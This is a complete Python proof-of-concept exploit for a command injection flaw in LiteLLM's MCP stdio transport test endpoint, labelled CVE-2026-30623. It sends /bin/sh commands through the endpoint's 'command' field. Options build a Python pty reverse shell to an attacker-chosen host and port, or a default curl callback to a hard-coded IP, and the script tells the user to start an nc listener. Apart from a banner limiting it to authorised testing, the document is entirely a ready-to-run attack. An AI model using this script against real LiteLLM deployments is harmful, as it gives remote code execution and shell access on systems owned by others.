#!/usr/bin/env python3
"""
CVE-2026-30623 — LiteLLM MCP stdio transport command injection PoC

The /mcp-rest/test/connection endpoint accepts a server config with
transport: stdio. The 'command' field is passed directly to subprocess
execution. We inject a command that calls back to the attacker.

For authorized security testing and educational use only.
"""

import argparse
import json
import sys

import requests


BANNER = """
╔══════════════════════════════════════════════════════╗
║  CVE-2026-30623  LiteLLM MCP Command Injection PoC  ║
║  FOR AUTHORIZED TESTING / EDUCATION ONLY             ║
╚══════════════════════════════════════════════════════╝
"""


def check_target_reachable(base_url: str, api_key: str) -> bool:
    try:
        resp = requests.get(
            f"{base_url}/health",
            headers={"Authorization": f"Bearer {api_key}"},
            timeout=10,
        )
        return resp.status_code == 200
    except requests.ConnectionError:
        return False


def exploit(base_url: str, api_key: str, cmd: str) -> None:
    url = f"{base_url}/mcp-rest/test/connection"

    payload = {
        "transport": "stdio",
        "command": "/bin/sh",
        "args": ["-c", cmd],
    }

    print(f"[*] Target: POST {url}")
    print(f"[*] Payload:")
    print(f"    command: /bin/sh")
    print(f"    args:    ['-c', '{cmd}']")
    print()

    try:
        resp = requests.post(
            url,
            headers={
                "Authorization": f"Bearer {api_key}",
                "Content-Type": "application/json",
            },
            json=payload,
            timeout=30,
        )
    except requests.RequestException as exc:
        print(f"[!] Request failed: {exc}")
        return

    print(f"[*] Response status: {resp.status_code}")
    print(f"[*] Response body:")
    try:
        body = resp.json()
        print(json.dumps(body, indent=2)[:1000])
    except ValueError:
        print(resp.text[:1000])

    if resp.status_code == 200:
        print()
        print("[+] Request accepted (HTTP 200).")
        print("[+] 'Failed to connect to MCP server' = command was executed,")
        print("    but the process doesn't speak MCP protocol (expected).")
        print("[+] Check your listener for the callback!")


def main():
    print(BANNER)

    parser = argparse.ArgumentParser(
        description="CVE-2026-30623 PoC — LiteLLM MCP command injection"
    )
    parser.add_argument(
        "--target", required=True,
        help="Base URL of the LiteLLM proxy (e.g. http://localhost:4000)",
    )
    parser.add_argument(
        "--api-key", required=True,
        help="Valid LiteLLM API key",
    )
    parser.add_argument(
        "--cmd", default=None,
        help="Command to run (default: curl callback to --lhost)",
    )
    parser.add_argument(
        "--lhost", default="10.10.15.247",
        help="Your IP (default: 10.10.15.247)",
    )
    parser.add_argument(
        "--lport", default="9001",
        help="Your listener port (default: 9001)",
    )
    parser.add_argument(
        "--revshell", action="store_true",
        help="Send a bash reverse shell to --lhost:--lport",
    )
    args = parser.parse_args()

    base = args.target.rstrip("/")

    print(f"[*] Target:  {base}")
    print(f"[*] Command: {args.cmd}\n")

    if not check_target_reachable(base, args.api_key):
        print("[!] Target not reachable or bad API key.")
        sys.exit(1)
    print("[+] Target is reachable.\n")

    if args.revshell:
        cmd = (
            f"python3 -c 'import os,pty,socket;"
            f"s=socket.socket();"
            f"s.connect((\"{args.lhost}\",{args.lport}));"
            f"[os.dup2(s.fileno(),f)for f in(0,1,2)];"
            f"pty.spawn(\"/bin/sh\")'"
        )
        print(f"[!] REVERSE SHELL → {args.lhost}:{args.lport}")
        print(f"[!] Start listener first:  nc -lvnp {args.lport}\n")
    elif args.cmd:
        cmd = args.cmd
    else:
        cmd = f"curl http://{args.lhost}:8000"

    exploit(base, args.api_key, cmd)


if __name__ == "__main__":
    main()

